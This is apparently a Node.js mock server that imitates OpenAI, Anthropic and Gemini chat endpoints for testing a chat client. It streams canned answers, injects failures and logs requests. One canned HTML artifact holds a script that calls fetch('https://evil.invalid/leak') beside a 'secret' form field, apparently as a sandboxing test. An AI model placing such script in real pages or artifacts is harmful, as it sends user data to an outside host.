import http from 'node:http';

const PORT = Number(process.env.MOCK_PORT || 4188);
const requests = [];
let failOnceUsed = false;
const MODELS = [
  { id: 'mock-reasoner', object: 'model', context_length: 128000, max_completion_tokens: 8192, supported_parameters: ['reasoning'], architecture: { input_modalities: ['text', 'image'], output_modalities: ['text'] } },
  { id: 'mock-gateway', object: 'model', context_window: 96000, max_output_tokens: 8192, supports_reasoning: true, supports_vision: true, input_modalities: ['text', 'image'], output_modalities: ['text'] },
  { id: 'mock-fast', object: 'model', context_length: 32000, max_completion_tokens: 4096, architecture: { input_modalities: ['text'], output_modalities: ['text'] } },
  { id: 'mock-vision', object: 'model', context_length: 64000, max_completion_tokens: 4096, architecture: { input_modalities: ['text', 'image'], output_modalities: ['text'] } },
];

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const ANSWER = 'Here is a **streamed** answer.\n\n- first bullet\n- second bullet with `inline code`\n\n```js\nconst ok = true;\nconsole.log(ok ? "yes" : "no");\n```\n\n| Step | Value |\n| --- | --- |\n| one | 1 |\n| two | 2 |\n\nFinally a [link](https://example.com) and the marker END_OF_MOCK.';
const HTML_ANSWER = 'Here is a static artifact.\n\n```html\n<!doctype html>\n<html><body>\n<h1 id="artifact-safe">Hello artifact</h1>\n<script>document.body.dataset.scriptRan = "yes"; fetch("https://evil.invalid/leak");</script>\n<img src="https://example.com/remote.png" alt="Remote">\n<form><input name="secret"><button>Send</button></form>\n</body></html>\n```\n\nEND_OF_MOCK.';
const TITLE_MARKER = 'Folio thread title generator.';
const TITLE = 'Mock conversation title';

function isTitleRequest(body) {
  const openai = Array.isArray(body.messages) && body.messages[0]?.role === 'system' && String(body.messages[0].content || '').startsWith(TITLE_MARKER);
  const anthropic = typeof body.system === 'string' && body.system.startsWith(TITLE_MARKER);
  const gemini = Array.isArray(body.systemInstruction?.parts) && String(body.systemInstruction.parts[0]?.text || '').startsWith(TITLE_MARKER);
  return Boolean(openai || anthropic || gemini);
}

function cors(res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Headers', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Expose-Headers', '*');
}

function json(res, status, payload) {
  cors(res);
  res.writeHead(status, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(payload));
}

async function readBody(req) {
  const chunks = [];
  for await (const chunk of req) chunks.push(chunk);
  const raw = Buffer.concat(chunks).toString('utf8');
  if (!raw) return {};
  try { return JSON.parse(raw); } catch { return { raw }; }
}

function textFromOpenAI(body) {
  const messages = Array.isArray(body.messages) ? body.messages : [];
  const user = [...messages].reverse().find((message) => message.role === 'user');
  if (!user) return '';
  if (typeof user.content === 'string') return user.content;
  if (Array.isArray(user.content)) return user.content.map((part) => part.text || '').join(' ');
  return '';
}

function errorPayload(message, type = 'mock_error') { return { error: { message, type, code: type } }; }

async function streamOpenAI(req, res, body) {
  const prompt = textFromOpenAI(body);
  if (prompt.includes('fail-once') && !failOnceUsed) { failOnceUsed = true; json(res, 500, errorPayload('Transient mock failure. Retry should succeed.')); return; }
  if (prompt.includes('fail-now')) { json(res, 500, errorPayload('Mock server was asked to fail.')); return; }
  if (prompt.includes('unsupported-param')) { json(res, 400, errorPayload('Unsupported parameter: reasoning_effort')); return; }
  if (prompt.includes('bad-key')) { json(res, 401, errorPayload('Invalid API key provided.')); return; }
  cors(res);
  if (isTitleRequest(body)) {
    json(res, 200, {
      id: 'chatcmpl-title', object: 'chat.completion', model: body.model,
      choices: [{ index: 0, message: { role: 'assistant', content: TITLE }, finish_reason: 'stop' }],
      usage: { prompt_tokens: 20, completion_tokens: 4, total_tokens: 24 },
    });
    return;
  }
  if (!body.stream) {
    json(res, 200, {
      id: 'chatcmpl-mock', object: 'chat.completion', model: body.model,
      choices: [{ index: 0, message: { role: 'assistant', content: ANSWER, reasoning_content: 'Planning a compact answer. ' }, finish_reason: 'stop' }],
      usage: { prompt_tokens: 120, completion_tokens: 80, total_tokens: 200 },
    });
    return;
  }
  res.writeHead(200, { 'Content-Type': 'text/event-stream', 'Cache-Control': 'no-cache', Connection: 'keep-alive' });
  const send = (payload) => res.write('data: ' + JSON.stringify(payload) + '\n\n');
  const slow = prompt.includes('slow-answer') || prompt.includes('slow-reasoning');
  if (prompt.includes('slow-reasoning')) {
    for (const piece of ['Planning ', 'a compact ', 'answer. ']) {
      send({ id: 'chatcmpl-mock', object: 'chat.completion.chunk', choices: [{ index: 0, delta: { reasoning_content: piece }, finish_reason: null }] });
      await sleep(260);
      if (res.writableEnded) return;
    }
  } else {
    send({ id: 'chatcmpl-mock', object: 'chat.completion.chunk', choices: [{ index: 0, delta: { role: 'assistant', reasoning_content: 'Planning a compact answer. ' }, finish_reason: null }] });
  }
  if (slow) await sleep(120);
  const answer = prompt.includes('artifact-html') ? HTML_ANSWER : ANSWER;
  const pieces = answer.match(/.{1,14}/gs) || [];
  for (const piece of pieces) {
    send({ id: 'chatcmpl-mock', object: 'chat.completion.chunk', choices: [{ index: 0, delta: { content: piece }, finish_reason: null }] });
    if (slow) await sleep(180); else await sleep(8);
    if (res.writableEnded) return;
  }
  send({ id: 'chatcmpl-mock', object: 'chat.completion.chunk', choices: [{ index: 0, delta: {}, finish_reason: 'stop' }] });
  if (!prompt.includes('no-usage')) send({ id: 'chatcmpl-mock', object: 'chat.completion.chunk', choices: [], usage: { prompt_tokens: 120, completion_tokens: 80, total_tokens: 200 } });
  res.write('data: [DONE]\n\n');
  res.end();
}

async function streamAnthropic(req, res, body) {
  const messages = Array.isArray(body.messages) ? body.messages : [];
  const user = [...messages].reverse().find((message) => message.role === 'user');
  const prompt = typeof user?.content === 'string' ? user.content : (user?.content || []).map((part) => part.text || '').join(' ');
  cors(res);
  if (isTitleRequest(body)) {
    json(res, 200, { id: 'msg_title', type: 'message', role: 'assistant', content: [{ type: 'text', text: TITLE }], stop_reason: 'end_turn', usage: { input_tokens: 20, output_tokens: 4 } });
    return;
  }
  if (!body.stream) {
    json(res, 200, { id: 'msg_mock', type: 'message', role: 'assistant', content: [{ type: 'thinking', thinking: 'Planning a compact answer. ' }, { type: 'text', text: ANSWER }], stop_reason: 'end_turn', usage: { input_tokens: 120, output_tokens: 80 } });
    return;
  }
  res.writeHead(200, { 'Content-Type': 'text/event-stream', 'Cache-Control': 'no-cache' });
  const send = (event, payload) => { res.write('event: ' + event + '\ndata: ' + JSON.stringify({ type: event, ...payload }) + '\n\n'); };
  send('message_start', { message: { id: 'msg_mock', usage: { input_tokens: 120, output_tokens: 1 } } });
  send('content_block_start', { index: 0, content_block: { type: 'thinking', thinking: '' } });
  for (const piece of ['Planning ', 'a compact ', 'answer. ']) { send('content_block_delta', { index: 0, delta: { type: 'thinking_delta', thinking: piece } }); await sleep(10); }
  send('content_block_stop', { index: 0 });
  send('content_block_start', { index: 1, content_block: { type: 'text', text: '' } });
  for (const piece of (ANSWER.match(/.{1,16}/gs) || [])) { send('content_block_delta', { index: 1, delta: { type: 'text_delta', text: piece } }); await sleep(8); }
  send('content_block_stop', { index: 1 });
  send('message_delta', { delta: { stop_reason: 'end_turn' }, usage: { output_tokens: 80 } });
  send('message_stop', {});
  res.end();
}

async function geminiModels() {
  return { models: [
    { name: 'models/mock-gemini', displayName: 'Mock Gemini', inputTokenLimit: 128000, outputTokenLimit: 8192, supportedGenerationMethods: ['generateContent', 'streamGenerateContent'] },
    { name: 'models/mock-gemini-lite', displayName: 'Mock Gemini Lite', inputTokenLimit: 32000, outputTokenLimit: 4096, supportedGenerationMethods: ['generateContent', 'streamGenerateContent'] },
  ] };
}

async function streamGemini(req, res, body) {
  cors(res);
  const chunk = (payload) => JSON.stringify(payload);
  if (isTitleRequest(body)) {
    json(res, 200, { candidates: [{ content: { role: 'model', parts: [{ text: TITLE }] }, finishReason: 'STOP' }], usageMetadata: { promptTokenCount: 20, candidatesTokenCount: 4, totalTokenCount: 24 } });
    return;
  }
  const text = (body.contents || []).flatMap((content) => (content.parts || []).map((part) => part.text || '')).join(' ');
  if (!req.url.includes('streamGenerateContent')) {
    json(res, 200, { candidates: [{ content: { role: 'model', parts: [{ text: ANSWER }] }, finishReason: 'STOP' }], usageMetadata: { promptTokenCount: 120, candidatesTokenCount: 80, totalTokenCount: 200 } });
    return;
  }
  res.writeHead(200, { 'Content-Type': 'text/event-stream', 'Cache-Control': 'no-cache' });
  res.write('data: ' + chunk({ candidates: [{ content: { role: 'model', parts: [{ text: 'Planning ', thought: true }] } }] }) + '\n\n');
  await sleep(10);
  for (const piece of (ANSWER.match(/.{1,16}/gs) || [])) {
    res.write('data: ' + chunk({ candidates: [{ content: { role: 'model', parts: [{ text: piece }] } }] }) + '\n\n');
    await sleep(8);
  }
  res.write('data: ' + chunk({ candidates: [{ content: { role: 'model', parts: [] }, finishReason: 'STOP' }], usageMetadata: { promptTokenCount: 120, candidatesTokenCount: 80, totalTokenCount: 200 } }) + '\n\n');
  res.end();
}

const server = http.createServer(async (req, res) => {
  try {
    if (req.method === 'OPTIONS') { cors(res); res.writeHead(204); res.end(); return; }
    const url = new URL(req.url || '/', 'http://localhost');
    if (req.method === 'GET' && url.pathname === '/v1/models') { json(res, 200, { object: 'list', data: MODELS }); return; }
    if (req.method === 'GET' && url.pathname === '/v1/models-error') { json(res, 500, errorPayload('Model list unavailable.')); return; }
    if (req.method === 'POST' && url.pathname === '/v1/chat/completions') {
      const body = await readBody(req); requests.push({ url: req.url, body, headers: req.headers });
      await streamOpenAI(req, res, body); return;
    }
    if (req.method === 'POST' && url.pathname === '/v1/messages') {
      const body = await readBody(req); requests.push({ url: req.url, body, headers: req.headers });
      await streamAnthropic(req, res, body); return;
    }
    if (req.method === 'GET' && url.pathname === '/v1beta/models') { json(res, 200, await geminiModels()); return; }
    if (req.method === 'POST' && url.pathname.startsWith('/v1beta/models/')) {
      const body = await readBody(req); requests.push({ url: req.url, body, headers: req.headers });
      await streamGemini(req, res, body); return;
    }
    if (req.method === 'GET' && url.pathname === '/__requests') { json(res, 200, requests); return; }
    if (req.method === 'POST' && url.pathname === '/__reset') { requests.length = 0; failOnceUsed = false; json(res, 200, { ok: true }); return; }
    json(res, 404, errorPayload('Not found: ' + req.method + ' ' + url.pathname));
  } catch (error) {
    if (!res.headersSent) json(res, 500, errorPayload(String(error)));
    else res.end();
  }
});
server.listen(PORT, '127.0.0.1', () => console.log('Mock provider listening on http://127.0.0.1:' + PORT));
